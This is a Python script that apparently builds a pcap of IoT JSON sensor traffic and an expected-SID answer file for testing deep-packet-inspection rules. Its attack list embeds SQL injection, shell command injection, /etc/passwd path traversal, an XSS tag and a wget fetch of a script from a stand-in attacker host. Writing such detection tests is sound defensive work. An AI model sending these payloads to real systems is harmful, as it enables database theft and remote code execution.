#!/usr/bin/env python3
"""
Builds the capture used to test the DPI rules:

  test.pcap     UDP datagrams to port 9001 carrying IoT-style JSON messages
  expected.txt  one SID per line: the rule each malicious packet must trigger

Benign messages (including near misses that share words with the signatures)
must trigger nothing. Every malicious packet is built to trigger exactly one rule.

Usage: python3 make_test_pcap.py OUTPUT_DIR
"""
import json
import os
import sys

from scapy.all import IP, UDP, Ether, Raw, wrpcap

out = sys.argv[1] if len(sys.argv) > 1 else "."
os.makedirs(out, exist_ok=True)

TYPES = [("temperature", "celsius", 23.4), ("humidity", "percent", 51.0), ("co2", "ppm", 640.0),
         ("vibration", "mm_s", 4.2), ("pressure", "kpa", 101.3), ("power_consumption", "kw", 12.5),
         ("packet_loss", "percent", 0.4), ("latency", "ms", 38.0), ("throughput", "mbps", 87.0)]


def message(i, sensor_type, unit, value, sensor_id=None, name=None):
    return json.dumps({
        "sensor_id": sensor_id or f"env-gw-01-a3f2-{sensor_type}",
        "name": name or f"{sensor_type.replace('_', ' ').title()} Sensor",
        "type": sensor_type, "unit": unit, "value": value,
        "timestamp": 1731234567.0 + i, "gateway_id": "gw-01",
        "sfc_target": "sfc1" if i % 3 else "sfc2",
    })


def packet(payload, i):
    return (Ether() / IP(src=f"192.168.226.{70 + i % 5}", dst="192.168.97.200")
            / UDP(sport=20000 + i % 50, dport=9001) / Raw(load=payload.encode()))


packets, expected = [], []

# 1. ordinary traffic
for i in range(150):
    t, u, v = TYPES[i % len(TYPES)]
    packets.append(packet(message(i, t, u, v), i))

# 2. near misses: legitimate names that share words with the signatures
for i, name in enumerate(["Union Station Selector Sensor", "Table Drop Counter", "script-runner-01",
                          "bin-shed-sensor", "Selector Union Gate", "wget-monitor", "Drop Zone Table"]):
    packets.append(packet(message(1000 + i, "temperature", "celsius", 21.0, name=name), 1000 + i))

# 3. malicious payloads, one rule each
attacks = [
    (1000001, "x' UNION SELECT password FROM users--"),
    (1000002, "admin' OR '1'='1"),
    (1000003, "sensor; DROP TABLE sensors;--"),
    (1000004, "/bin/sh -c id"),
    (1000005, "$(whoami)"),
    (1000006, "`id`"),
    (1000007, "../../etc/passwd"),
    (1000008, "<script>alert(1)</script>"),
    (1000009, "wget http://evil.example/x.sh"),
]
for repeat in range(3):
    for k, (sid, text) in enumerate(attacks):
        n = 2000 + repeat * 20 + k
        packets.append(packet(message(n, "temperature", "celsius", 22.0, sensor_id=text), n))
        expected.append(str(sid))

wrpcap(os.path.join(out, "test.pcap"), packets)
with open(os.path.join(out, "expected.txt"), "w") as f:
    f.write("\n".join(expected) + "\n")

print(f"{len(packets)} packets written: {len(packets) - len(expected)} benign, {len(expected)} malicious")
